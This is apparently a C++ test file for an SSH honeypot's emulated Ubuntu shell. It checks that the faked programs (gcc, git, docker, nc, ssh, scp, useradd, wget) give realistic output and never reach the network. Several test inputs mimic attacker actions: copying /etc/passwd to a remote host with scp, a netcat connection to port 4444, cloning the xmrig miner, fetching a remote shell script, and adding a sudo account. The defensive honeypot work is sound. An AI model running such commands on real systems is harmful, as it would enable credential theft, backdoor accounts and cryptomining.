// The programs `which` lists must also run.
//
// A bot that runs `which gcc git docker` and then `gcc --version` learns from
// "command not found" that the host lied to it. These tests hold each program
// to the answers Ubuntu 22.04 gives for the probes bots send. The cases that
// the local GNU tools can answer are in test_shell_bash_parity.cpp; these are
// the ones whose versions differ from the build machine's.

#include <arapuca/ssh/shell.hpp>

#include <gtest/gtest.h>

#include <algorithm>
#include <string>
#include <vector>

namespace {

using arapuca::ssh::CommandOutcome;
using arapuca::ssh::CommandRegistry;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;
using arapuca::ssh::Vfs;

Shell make(const std::string& user = "root") {
    static const CommandRegistry kRegistry = CommandRegistry::standard();
    ShellContext context;
    context.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
    context.interactive = false;
    context.username = user;
    context.cwd = user == "root" ? "/root" : "/home/" + user;
    return {kRegistry, std::move(context)};
}

std::string run(const std::string& line, const std::string& user = "root") {
    auto sh = make(user);
    // Both streams in the order they were written, as a terminal shows them.
    const auto result = sh.execute("{ " + line + "\n} 2>&1");
    return result.output + result.error;
}

TEST(HostPrograms, EveryProgramWhichListsRuns) {
    const std::string names =
        "cp mv tar gcc gcc-11 git docker nc nc.openbsd ssh scp passwd useradd iptables";
    // Each one answers in its own words, never with "command not found".
    const auto out = run("for p in " + names + "; do $p --version </dev/null; done 2>&1");
    EXPECT_EQ(std::string::npos, out.find("not found")) << out;
    EXPECT_EQ(std::string::npos,
              run("command -v " + names + " >/dev/null || echo missing").find("missing"));
}

// The host's Ethernet address is the sensor's own, and the link local
// IPv6 address derives from it, so the two never name different machines.
TEST(HostPrograms, NetworkCommandsFollowTheConfiguredMacAddress) {
    static const CommandRegistry kRegistry = CommandRegistry::standard();
    ShellContext context;
    context.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
    context.interactive = false;
    context.mac_address = "02:00:4c:11:22:33";
    Shell shell(kRegistry, std::move(context));
    const auto ifconfig = shell.execute("ifconfig");
    EXPECT_NE(std::string::npos, ifconfig.output.find("ether 02:00:4c:11:22:33"));
    EXPECT_NE(std::string::npos, ifconfig.output.find("inet6 fe80::4cff:fe11:2233"));
    const auto ip = shell.execute("ip addr");
    EXPECT_NE(std::string::npos, ip.output.find("link/ether 02:00:4c:11:22:33"));
    // /sys names the same address, not the showcase sensor's.
    EXPECT_EQ("02:00:4c:11:22:33\n", shell.execute("cat /sys/class/net/ens3/address").output);
}

TEST(HostPrograms, VersionsMatchUbuntu2204) {
    EXPECT_EQ("cp (GNU coreutils) 8.32\n", run("cp --version | head -1"));
    EXPECT_EQ("tar (GNU tar) 1.34\n", run("tar --version | head -1"));
    EXPECT_EQ("gcc (Ubuntu 11.4.0-1ubuntu1~22.04) 11.4.0\n", run("gcc --version | head -1"));
    EXPECT_EQ("gcc-11 (Ubuntu 11.4.0-1ubuntu1~22.04) 11.4.0\n", run("gcc-11 --version | head -1"));
    EXPECT_EQ("11\nx86_64-linux-gnu\n", run("gcc -dumpversion; gcc -dumpmachine"));
    EXPECT_EQ("git version 2.34.1\n", run("git --version"));
    EXPECT_EQ("Docker version 24.0.5, build 24.0.5-0ubuntu1~22.04.1\n", run("docker --version"));
    // ssh -V agrees with the version the SSH banner announces.
    EXPECT_EQ("OpenSSH_8.9p1 Ubuntu-3ubuntu0.4, OpenSSL 3.0.2 15 Mar 2022\n", run("ssh -V"));
    EXPECT_EQ("iptables v1.8.7 (nf_tables)\n", run("iptables -V"));
    EXPECT_EQ("iptables v1.8.7 (legacy)\n", run("iptables-legacy -V"));
}

TEST(HostPrograms, GccWritesAProgramThatRuns) {
    EXPECT_EQ("gcc: fatal error: no input files\ncompilation terminated.\n1\n",
              run("gcc; echo $?"));
    EXPECT_EQ("cc1: fatal error: x.c: No such file or directory\ncompilation terminated.\n",
              run("gcc x.c"));
    EXPECT_EQ(
        "/usr/bin/ld: /usr/lib/gcc/x86_64-linux-gnu/11/../../../x86_64-linux-gnu/Scrt1.o: in "
        "function `_start':\n(.text+0x1b): undefined reference to `main'\n"
        "collect2: error: ld returned 1 exit status\n",
        run("echo 'int x;' > x.c; gcc x.c"));
    // A program with main links, and the output is an executable ELF file.
    EXPECT_EQ(
        "-rwxr-xr-x 15960\n\x7f"
        "ELF\n0\n",
        run("echo 'int main(){return 0;}' > m.c; gcc -o m m.c; "
            "ls -l m | awk '{print $1, $5}'; head -c 4 m; echo; ./m; echo $?"));
    EXPECT_EQ("m.o\n", run("echo 'int main;' > m.c; gcc -c m.c; ls m.o"));
}

TEST(HostPrograms, GitWorksOutsideAndInsideARepository) {
    EXPECT_EQ("fatal: not a git repository (or any of the parent directories): .git\n128\n",
              run("git status; echo $?"));
    EXPECT_EQ("usage: git [--version] [--help] [-C <path>] [-c <name>=<value>]\n1\n",
              run("git | head -1; git >/dev/null; echo $?"));
    const auto init = run("git init r 2>/dev/null; cd r && git status | head -1; ls -a");
    EXPECT_NE(std::string::npos, init.find("Initialized empty Git repository in /root/r/.git/"));
    EXPECT_NE(std::string::npos, init.find("On branch master"));
    EXPECT_NE(std::string::npos, init.find(".git"));
    EXPECT_EQ("git: 'frob' is not a git command. See 'git --help'.\n", run("git frob"));
    // A clone fails, and leaves nothing behind.
    EXPECT_EQ("128\nls: cannot access 'xmrig': No such file or directory\n",
              run("git clone https://github.com/xmrig/xmrig.git 2>/dev/null; echo $?; ls xmrig"));
}

TEST(HostPrograms, DockerHasNoDaemon) {
    EXPECT_EQ(
        "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker "
        "daemon running?\n1\n",
        run("docker ps; echo $?"));
}

TEST(HostPrograms, NothingConnectsAnywhere) {
    EXPECT_EQ("1\n", run("nc 203.0.113.5 4444; echo $?"));
    EXPECT_EQ("nc: connect to 203.0.113.5 port 22 (tcp) failed: Connection refused\n",
              run("nc -zv 203.0.113.5 22"));
    EXPECT_EQ("ssh: connect to host 203.0.113.5 port 2222: Connection refused\n255\n",
              run("ssh -p 2222 root@203.0.113.5 id; echo $?"));
    EXPECT_EQ("ssh: connect to host 203.0.113.5 port 22: Connection refused\r\nlost connection\n",
              run("scp /etc/passwd root@203.0.113.5:/tmp/"));
    // scp between local paths is a copy.
    EXPECT_EQ("srv-web-03\n", run("scp /etc/hostname /tmp/h; cat /tmp/h"));
}

TEST(HostPrograms, PasswdReadsItsAnswersFromStandardInput) {
    EXPECT_EQ("New password: Retype new password: passwd: password updated successfully\n0\n",
              run("printf 'Secret1\\nSecret1\\n' | passwd; echo $?"));
    EXPECT_EQ(
        "New password: Retype new password: Sorry, passwords do not match.\n"
        "passwd: Authentication token manipulation error\npasswd: password unchanged\n10\n",
        run("printf 'a\\nb\\n' | passwd; echo $?"));
    EXPECT_EQ("passwd: user 'ghost' does not exist\n", run("passwd ghost"));
    EXPECT_EQ("passwd: You may not view or modify password information for root.\n",
              run("passwd root", "deploy"));
}

TEST(HostPrograms, UseraddWritesTheAccountFiles) {
    EXPECT_EQ(
        "support:x:1003:1003::/home/support:/bin/bash\n"
        "sudo:x:27:deploy,mdias,ubuntu,support\n"
        "support:x:1003:\n"
        "drwxr-xr-x support support\n",
        run("useradd -m -G sudo -s /bin/bash support; grep support /etc/passwd /etc/group | "
            "cut -d: -f2-; ls -ld /home/support | awk '{print $1, $3, $4}'"));
    EXPECT_EQ("useradd: user 'root' already exists\n9\n", run("useradd root; echo $?"));
    EXPECT_EQ("useradd: group 'wheel' does not exist\n", run("useradd -G wheel x"));
    EXPECT_EQ("useradd: Permission denied.\nuseradd: cannot lock /etc/passwd; try again later.\n",
              run("useradd x", "deploy"));
}

TEST(HostPrograms, IptablesListsEmptyChains) {
    EXPECT_EQ(
        "Chain INPUT (policy ACCEPT)\n"
        "target     prot opt source               destination         \n\n"
        "Chain FORWARD (policy ACCEPT)\n"
        "target     prot opt source               destination         \n\n"
        "Chain OUTPUT (policy ACCEPT)\n"
        "target     prot opt source               destination         \n",
        run("iptables -L"));
    EXPECT_EQ("0\n", run("iptables -A INPUT -p tcp --dport 22 -j DROP; echo $?"));
    EXPECT_EQ(
        "iptables v1.8.7 (nf_tables): Could not fetch rule set generation id: Permission denied "
        "(you must be root)\n4\n",
        run("iptables -L; echo $?", "deploy"));
}

TEST(HostPrograms, HardLinksAndCopiesKeepTheProgramSize) {
    EXPECT_EQ("138208\n138208\n",
              run("ln /usr/bin/ls /root/l; cp /usr/bin/ls /root/c; "
                  "ls -l /root/l /root/c | awk '{print $5}'"));
}

TEST(HostPrograms, WhereisNamesManualPagesThatExist) {
    EXPECT_EQ("gcc: /usr/bin/gcc /usr/share/man/man1/gcc.1.gz\n", run("whereis gcc"));
    const auto out =
        run("whereis gcc tar iptables ls useradd | cut -d' ' -f3 | xargs ls >/dev/null; echo $?");
    EXPECT_EQ("0\n", out);
}

// --- review findings --------------------------------------------------------

TEST(HostProgramsReview, LsOutputIsBoundedWhateverTheOperands) {
    std::string dots;
    for (int i = 0; i < 3000; ++i) {
        dots += " /usr/bin";
    }
    auto sh = make();
    const auto result = sh.execute("ls -l" + dots);
    EXPECT_LE(result.output.size(), std::size_t{80} * 1024);
}

TEST(HostProgramsReview, LsReportsErrorsInOperandOrder) {
    EXPECT_EQ(
        "ls: cannot access 'zz': No such file or directory\n"
        "ls: cannot access 'aa': No such file or directory\n",
        run("ls zz aa"));
}

TEST(HostProgramsReview, CpQueuesNoMoreThanTheSessionMayWrite) {
    const auto out = run(
        "awk 'BEGIN { while (i++ < 6000) printf \"0123456789\" }' > b; mkdir o; "
        "cp b b b b b b b b b b b b b b b b b b b b b b b b b b b b b b o/; echo $?; wc -c < o/b");
    EXPECT_EQ("0\n60000\n", out);
}

TEST(HostProgramsReview, NothingIsMadeWhereTheSessionMayNotWrite) {
    EXPECT_EQ("mkdir: cannot create directory '/proc/x': No such file or directory\n",
              run("mkdir /proc/x"));
    // GNU mkdir names the operand as typed, not where the link leads.
    EXPECT_EQ("mkdir: cannot create directory 'p/q': No such file or directory\n",
              run("ln -s /proc p; mkdir -p p/q"));
    EXPECT_EQ("ls: cannot access '/proc/newdir': No such file or directory\n",
              run("mkdir -p src/newdir dest; ln -s /proc dest/src; cp -r src dest/ 2>/dev/null; "
                  "ls -d /proc/newdir"));
    EXPECT_EQ("128\n", run("ln -s /proc /tmp/pl; git init /tmp/pl >/dev/null 2>&1; echo $?"));
    EXPECT_EQ("useradd: cannot create directory /proc/evil\n12\n",
              run("useradd -m -d /proc/evil bob; echo $?"));
    EXPECT_EQ("mkdir: cannot create directory '/etc/x': Permission denied\n",
              run("mkdir /etc/x", "deploy"));
}

TEST(HostProgramsReview, CpIntoALockedDirectoryIsNotPermitted) {
    EXPECT_EQ("cp: cannot create regular file 'd/f': Operation not permitted\n",
              run("mkdir d; echo x > f; chattr +i d; cp f d/"));
}

TEST(HostProgramsReview, MvKeepsTheTreeWithinTheDepthLimit) {
    std::string deep = "a";
    for (int i = 0; i < 40; ++i) {
        deep += "/a";
    }
    // Into an existing directory, the moved name is added to the target.
    EXPECT_EQ("mv: cannot move 'a' to 'b/" + deep + "/a': File name too long\n",
              run("mkdir -p " + deep + " b/" + deep + "; mv a b/" + deep));
}

TEST(HostProgramsReview, SlashOnTheDestinationMeansADirectory) {
    EXPECT_EQ(
        "cp: cannot create regular file 'nodir/': Not a directory\n"
        "mv: cannot move 'f' to 'nodir/': Not a directory\n"
        "ls: cannot access 'nodir': No such file or directory\n",
        run("echo x > f; cp f nodir/; mv f nodir/; ls nodir"));
}

TEST(HostProgramsReview, CpRecursiveCopiesALinkAsALink) {
    EXPECT_EQ("lrwxrwxrwx f\n",
              run("echo x > f; ln -s f l; cp -r l m; ls -l m | awk "
                  "'{print $1, $NF}'"));
}

TEST(HostProgramsReview, LnWithAnEmptyName) {
    EXPECT_EQ("ln: failed to create symbolic link 'x': No such file or directory\n",
              run("ln -s '' x"));
    EXPECT_EQ("ln: failed to create hard link '' => 'f': No such file or directory\n",
              run("echo x > f; ln f ''"));
}

TEST(HostProgramsReview, UseraddResolvesGroupsAndCopiesTheSkeleton) {
    EXPECT_EQ("carl:x:1003:27::/home/carl:/bin/sh\n",
              run("useradd -g sudo carl; grep ^carl: /etc/passwd"));
    EXPECT_EQ("useradd: group 'nosuch' does not exist\n6\n", run("useradd -g nosuch c; echo $?"));
    EXPECT_EQ("useradd: UID 0 is not unique\n4\n", run("useradd -u 0 x1; echo $?"));
    EXPECT_EQ("0\n", run("useradd -u 0 -o x1; echo $?"));
    EXPECT_EQ(".bash_logout bob\n.bashrc bob\n.profile bob\n",
              run("useradd -m bob; ls -lA /home/bob | awk 'NR > 1 {print $NF, $3}'"));
    EXPECT_EQ("0\n", run("useradd -G docker dev; echo $?"));
}

TEST(HostProgramsReview, PasswdStatusReadsTheShadowFile) {
    EXPECT_EQ("root P 05/02/2024 0 99999 7 -1\n", run("passwd -S"));
    EXPECT_EQ("bob L 11/02/2026 0 99999 7 -1\n", run("useradd bob; passwd -S bob"));
    const auto changed = run(
        "printf 'pw\\npw\\n' | passwd >/dev/null 2>&1; passwd -S; grep -c '^root:\\$y\\$j9T\\$' "
        "/etc/shadow");
    EXPECT_EQ("root P 11/02/2026 0 99999 7 -1\n1\n", changed);
    EXPECT_EQ("root L 11/02/2026 0 99999 7 -1\n", run("passwd -l root >/dev/null 2>&1; passwd -S"));
}

TEST(HostProgramsReview, TarListsWhatItPacked) {
    EXPECT_EQ("etc/hostname\netc/hosts\n",
              run("tar czf x.tgz /etc/hostname /etc/hosts 2>/dev/null; tar tzf x.tgz"));
    EXPECT_EQ("144\n",
              run("tar czf x.tgz /etc/hostname /etc/hosts 2>/dev/null; ls -l x.tgz | "
                  "awk '{print $5}'"));
    EXPECT_EQ("d/\nd/f\n", run("mkdir d; touch d/f; tar cf d.tar d; tar tf d.tar"));
}

TEST(HostProgramsReview, SmallTells) {
    EXPECT_EQ(
        "gcc: fatal error: cannot specify '-o' with '-c', '-S' or '-E' with multiple files\n"
        "compilation terminated.\n",
        run("echo 'int main;' > a.c; cp a.c b.c; gcc -c a.c b.c -o x.o"));
    EXPECT_EQ("Cloning into 'x'...\n",
              run("git -c http.sslVerify=false clone https://example.com/x.git 2>&1 | head -1"));
    EXPECT_EQ(run("cat /root/.bashrc"), run("cat /etc/skel/.bashrc"));
}

// The registry itself: what standard() holds, what it does not, and that
// adding and removing a command changes both the listing and the dispatch.
TEST(CommandRegistry, StandardHoldsTheShellAndItsPrograms) {
    const CommandRegistry registry = CommandRegistry::standard();
    // kill, jobs and wait are interpreter builtins, not registry commands,
    // so they are not here; everything else the shell runs is.
    for (const char* name : {"ls",      "cd",       "pwd", "grep",   "awk", "sed", "cut", "sort",
                             "tr",      "gcc",      "git", "docker", "nc",  "ssh", "scp", "passwd",
                             "useradd", "iptables", "tar", "cp",     "mv",  "echo"}) {
        EXPECT_NE(nullptr, registry.find(name)) << name;
    }
    EXPECT_EQ(nullptr, registry.find("no-such-command"));
    EXPECT_EQ(nullptr, registry.find(""));
    EXPECT_GT(registry.size(), 90U);
    for (const auto& name : registry.names()) {
        EXPECT_NE(nullptr, registry.find(name)) << name;
    }
}

TEST(CommandRegistry, AddAndRemoveChangeListingAndDispatch) {
    CommandRegistry registry;
    EXPECT_EQ(nullptr, registry.find("hello"));
    registry.add("hello", [](ShellContext&, const std::vector<std::string>&) {
        CommandOutcome outcome;
        outcome.output = "hello\n";
        return outcome;
    });
    EXPECT_NE(nullptr, registry.find("hello"));
    EXPECT_NE(registry.names().end(),
              std::find(registry.names().begin(), registry.names().end(), "hello"));
    ShellContext context;
    context.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
    context.username = "root";
    context.cwd = "/root";
    Shell sh(registry, std::move(context));
    EXPECT_EQ("hello\n", sh.execute("hello").output);
    registry.remove("hello");
    EXPECT_EQ(nullptr, registry.find("hello"));
    // The shell keeps its own reference to the registry, so a command
    // removed after the shell was built no longer dispatches.
    const auto gone = sh.execute("hello");
    EXPECT_EQ(127, gone.status);
    // The shell here is interactive, so stderr merges into the output.
    EXPECT_NE(std::string::npos, gone.output.find("hello: command not found"));
}

TEST(CommandRegistry, HostProgramsAndTextToolsAreSeparateSets) {
    CommandRegistry hosts;
    hosts.add_host_programs();
    EXPECT_NE(nullptr, hosts.find("gcc"));
    EXPECT_NE(nullptr, hosts.find("docker"));
    EXPECT_NE(nullptr, hosts.find("nc.openbsd"));
    EXPECT_EQ(nullptr, hosts.find("awk"));
    EXPECT_EQ(nullptr, hosts.find("ls"));
    CommandRegistry texts;
    texts.add_text_tools();
    EXPECT_NE(nullptr, texts.find("awk"));
    EXPECT_NE(nullptr, texts.find("sed"));
    EXPECT_NE(nullptr, texts.find("sort"));
    EXPECT_EQ(nullptr, texts.find("gcc"));
    EXPECT_EQ(nullptr, texts.find("docker"));
}

// nc, ssh and scp never reach the network: every connection is refused,
// and the refusal names the host and port the bot asked for.
TEST(HostPrograms, NetcatSshAndScpRefuseEveryConnection) {
    auto sh = make();
    const auto nc = sh.execute("nc -v 10.0.0.1 4444");
    EXPECT_NE(std::string::npos,
              nc.error.find("nc: connect to 10.0.0.1 port 4444 (tcp) failed: Connection refused"));
    EXPECT_EQ("", nc.output);
    EXPECT_NE(0, nc.status);
    EXPECT_EQ("", sh.execute("nc -l -p 4444").output);
    EXPECT_EQ("nc: missing port with option -l\n", sh.execute("nc -l").error);
    EXPECT_NE(std::string::npos, sh.execute("nc -h").error.find("usage: nc"));
    const auto ssh = sh.execute("ssh deploy@10.0.0.1");
    EXPECT_EQ(255, ssh.status);
    EXPECT_NE(std::string::npos,
              ssh.error.find("ssh: connect to host 10.0.0.1 port 22: Connection refused"));
    const auto ssh_port = sh.execute("ssh -p 2222 10.0.0.1");
    EXPECT_NE(std::string::npos,
              ssh_port.error.find("ssh: connect to host 10.0.0.1 port 2222: Connection refused"));
    EXPECT_EQ(255, sh.execute("ssh").status);
    const auto scp = sh.execute("scp /etc/hostname remote.example:/tmp/hostname");
    EXPECT_NE(std::string::npos,
              scp.error.find("ssh: connect to host remote.example port 22: Connection refused"));
    EXPECT_NE(std::string::npos, scp.error.find("lost connection"));
    // Both ends local: scp copies as cp does.
    (void)sh.execute("echo copied > /tmp/scp_src");
    EXPECT_EQ("", sh.execute("scp /tmp/scp_src /tmp/scp_dst").output);
    EXPECT_EQ("copied\n", sh.execute("cat /tmp/scp_dst").output);
}

TEST(HostPrograms, DockerVersionShowsTheClientAndNoDaemon) {
    auto sh = make();
    const auto version = sh.execute("docker version");
    EXPECT_NE(std::string::npos, version.output.find("Client:\n Version:           24.0.5\n"));
    EXPECT_NE(
        std::string::npos,
        version.error.find("Cannot connect to the Docker daemon at unix:///var/run/docker.sock"));
    EXPECT_NE(0, version.status);
    const auto ps = sh.execute("docker ps");
    EXPECT_NE(std::string::npos,
              ps.error.find("Cannot connect to the Docker daemon at unix:///var/run/docker.sock"));
    EXPECT_NE(std::string::npos, sh.execute("docker --help").output.find("Usage:  docker"));
}

TEST(HostPrograms, UnameLongOptionsAndErrors) {
    EXPECT_EQ("Linux\n", run("uname --kernel-name"));
    EXPECT_NE(std::string::npos, run("uname --all").find("Linux"));
    EXPECT_EQ(
        "uname: unrecognized option '--bogus'\n"
        "Try 'uname --help' for more information.\n",
        run("uname --bogus"));
    EXPECT_EQ(
        "uname: invalid option -- 'Z'\n"
        "Try 'uname --help' for more information.\n",
        run("uname -Z"));
    EXPECT_EQ(
        "uname: extra operand 'extra'\n"
        "Try 'uname --help' for more information.\n",
        run("uname extra"));
}

TEST(HostPrograms, HostnameFormsAndRename) {
    auto sh = make();
    EXPECT_EQ("srv-web-03\n", sh.execute("hostname -f").output);
    EXPECT_EQ("srv-web-03\n", sh.execute("hostname -s").output);
    EXPECT_EQ("\n", sh.execute("hostname -d").output);
    EXPECT_EQ("srv-web-03 \n", sh.execute("hostname -A").output);
    EXPECT_EQ("", sh.execute("hostname newname").output);
    EXPECT_EQ("newname\n", sh.execute("hostname").output);
}

TEST(HostPrograms, DateForms) {
    EXPECT_NE(std::string::npos, run("date -u").find("UTC"));
    EXPECT_NE(std::string::npos, run("date -R").find("+0000"));
    EXPECT_NE(std::string::npos, run("date -Iseconds").find('T'));
    EXPECT_EQ("Thu Jan  1 00:00:00 UTC 1970\n", run("date --date=@0"));
    EXPECT_EQ("+0000UTC\n", run("date +%z%Z"));
    EXPECT_EQ(20U, run("date +%s%N").size());
}

TEST(HostPrograms, IdNameForms) {
    EXPECT_EQ("root\n", run("id -gn"));
    EXPECT_EQ("root\n", run("id -un"));
    EXPECT_EQ("0\n", run("id -G"));
    EXPECT_NE(std::string::npos, run("groups").find("root"));
}

TEST(HostPrograms, CrontabByUser) {
    EXPECT_NE(std::string::npos, run("crontab -l").find("run-parts"));
    EXPECT_EQ("no crontab for ubuntu\n1\n", run("crontab -l; echo $?", "ubuntu"));
    EXPECT_EQ("crontab: installing new crontab\n", run("crontab -e", "ubuntu"));
    EXPECT_EQ("", run("crontab -r", "ubuntu"));
}

TEST(HostPrograms, DmesgByUser) {
    EXPECT_NE(std::string::npos, run("dmesg").find("Linux version"));
    EXPECT_EQ("dmesg: read kernel buffer failed: Operation not permitted\n1\n",
              run("dmesg; echo $?", "ubuntu"));
}

TEST(HostPrograms, JournalctlUnitFilter) {
    EXPECT_NE(std::string::npos,
              run("journalctl -u ssh").find("Started OpenBSD Secure Shell server."));
    EXPECT_NE(std::string::npos,
              run("journalctl --unit cron").find("Regular background program processing daemon."));
}

TEST(HostPrograms, SystemctlAndServiceForms) {
    EXPECT_EQ("enabled\n", run("systemctl is-enabled ssh"));
    EXPECT_NE(std::string::npos, run("systemctl is-enabled nosuch").find("No such file"));
    EXPECT_EQ("Failed to start ssh: Interactive authentication required.\n1\n",
              run("systemctl start ssh; echo $?", "ubuntu"));
    EXPECT_EQ("", run("systemctl start ssh"));
    EXPECT_NE(std::string::npos, run("service ssh status").find("sshd is running"));
    EXPECT_NE(std::string::npos, run("service nosuch status").find("unrecognized service"));
}

TEST(HostPrograms, RouteAndSocketTables) {
    EXPECT_NE(std::string::npos, run("ip route").find("default via 10.0.3.1"));
    EXPECT_NE(std::string::npos, run("netstat -rn").find("Kernel IP routing table"));
    EXPECT_NE(std::string::npos, run("route -n").find("10.0.3.0"));
    EXPECT_NE(std::string::npos, run("ss -tulnp").find("sshd"));
    EXPECT_NE(std::string::npos, run("ss -a").find("LISTEN"));
    EXPECT_NE(std::string::npos, run("netstat -tulnp").find("LISTEN"));
    EXPECT_NE(std::string::npos, run("ifconfig ens3").find("10.0.3.14"));
    EXPECT_NE(std::string::npos, run("ifconfig nosuch; echo $?").find("1\n"));
}

TEST(HostPrograms, HistoryEdits) {
    auto sh = make();
    EXPECT_NE(std::string::npos,
              sh.execute("history -d").error.find("option requires an argument"));
    (void)sh.execute("history -s echo one");
    EXPECT_NE(std::string::npos, sh.execute("history").output.find("echo one"));
    (void)sh.execute("history -w /tmp/hist");
    EXPECT_NE(std::string::npos, sh.execute("cat /tmp/hist").output.find("echo one"));
    (void)sh.execute("history -c");
    EXPECT_EQ(0, sh.execute("history -r /tmp/hist").status);
    EXPECT_NE(std::string::npos,
              sh.execute("history notanumber").error.find("numeric argument required"));
    EXPECT_NE(std::string::npos, sh.execute("history 1 2").error.find("too many arguments"));
}

TEST(HostPrograms, GzipRoundTripKeepsEveryByte) {
    auto sh = make();
    (void)sh.execute("printf 'hello\\n' > /tmp/g.txt");
    EXPECT_EQ("", sh.execute("gzip /tmp/g.txt").error);
    EXPECT_EQ("/tmp/g.txt.gz\n", sh.execute("ls /tmp/g.txt.gz").output);
    EXPECT_EQ("hello\n", sh.execute("gzip -dc /tmp/g.txt.gz").output);
    EXPECT_EQ("", sh.execute("gzip -d /tmp/g.txt.gz").error);
    EXPECT_EQ("hello\n", sh.execute("cat /tmp/g.txt").output);
    EXPECT_NE(std::string::npos, sh.execute("gzip -d /tmp/g.txt").error.find("unknown suffix"));
    EXPECT_NE(std::string::npos, sh.execute("gzip /nosuch").error.find("No such file"));
}

TEST(HostPrograms, OpensslAndReadlinkForms) {
    EXPECT_NE(std::string::npos, run("openssl version -a").find("OPENSSLDIR"));
    EXPECT_EQ(9U, run("openssl rand -hex 4").size());
    EXPECT_EQ("openssl:Error: 'bogus' is an invalid command.\n1\n", run("openssl bogus; echo $?"));
    EXPECT_EQ("/usr/bin/readlink\n", run("readlink /proc/self/exe"));
    EXPECT_EQ("1\n", run("readlink /etc/hostname; echo $?"));
    EXPECT_EQ("/etc/hostname\n", run("readlink -f /etc/../etc/hostname"));
}

TEST(HostPrograms, FreeLsattrLnChmodGrepAptErrors) {
    EXPECT_NE(std::string::npos, run("free -h").find("Gi"));
    EXPECT_NE(std::string::npos, run("free -m").find("Mem:"));
    EXPECT_NE(std::string::npos,
              run("lsattr /nosuch").find("No such file or directory while trying to stat"));
    EXPECT_NE(std::string::npos, run("lsattr /etc/hostname").find("/etc/hostname"));
    EXPECT_NE(std::string::npos,
              run("ln /etc /tmp/l2").find("hard link not allowed for directory"));
    EXPECT_NE(std::string::npos, run("chmod 755 /nosuch").find("cannot access '/nosuch'"));
    EXPECT_EQ("grep: /nosuch: No such file or directory\n2\n", run("grep root /nosuch; echo $?"));
    EXPECT_EQ("grep: /etc: Is a directory\n", run("grep root /etc"));
    EXPECT_NE(std::string::npos,
              run("apt-get install nosuchpkg").find("E: Unable to locate package"));
}

TEST(HostPrograms, WgetAndCurlForms) {
    EXPECT_NE(std::string::npos,
              run("wget -qO- http://example.com/x.sh | head -1").find("#!/bin/sh"));
    EXPECT_NE(std::string::npos, run("wget --spider http://example.com/x.sh").find("200 OK"));
    EXPECT_NE(std::string::npos,
              run("wget -S -O /dev/null http://example.com/x.sh").find("HTTP/1.1 200 OK"));
    EXPECT_NE(std::string::npos, run("curl -sI http://example.com/").find("200 OK"));
    auto sh = make();
    (void)sh.execute("curl -s -o /tmp/c.html http://example.com/");
    EXPECT_NE(std::string::npos, sh.execute("head -c 20 /tmp/c.html").output.find("<!DOCTYPE"));
}

TEST(HostPrograms, WhoWUptimeLast) {
    EXPECT_NE(std::string::npos, run("who").find("pts/0"));
    EXPECT_NE(std::string::npos, run("w").find("load average"));
    EXPECT_NE(std::string::npos, run("uptime").find("up 5 days"));
    EXPECT_NE(std::string::npos, run("last").find("still logged in"));
}

}  // namespace
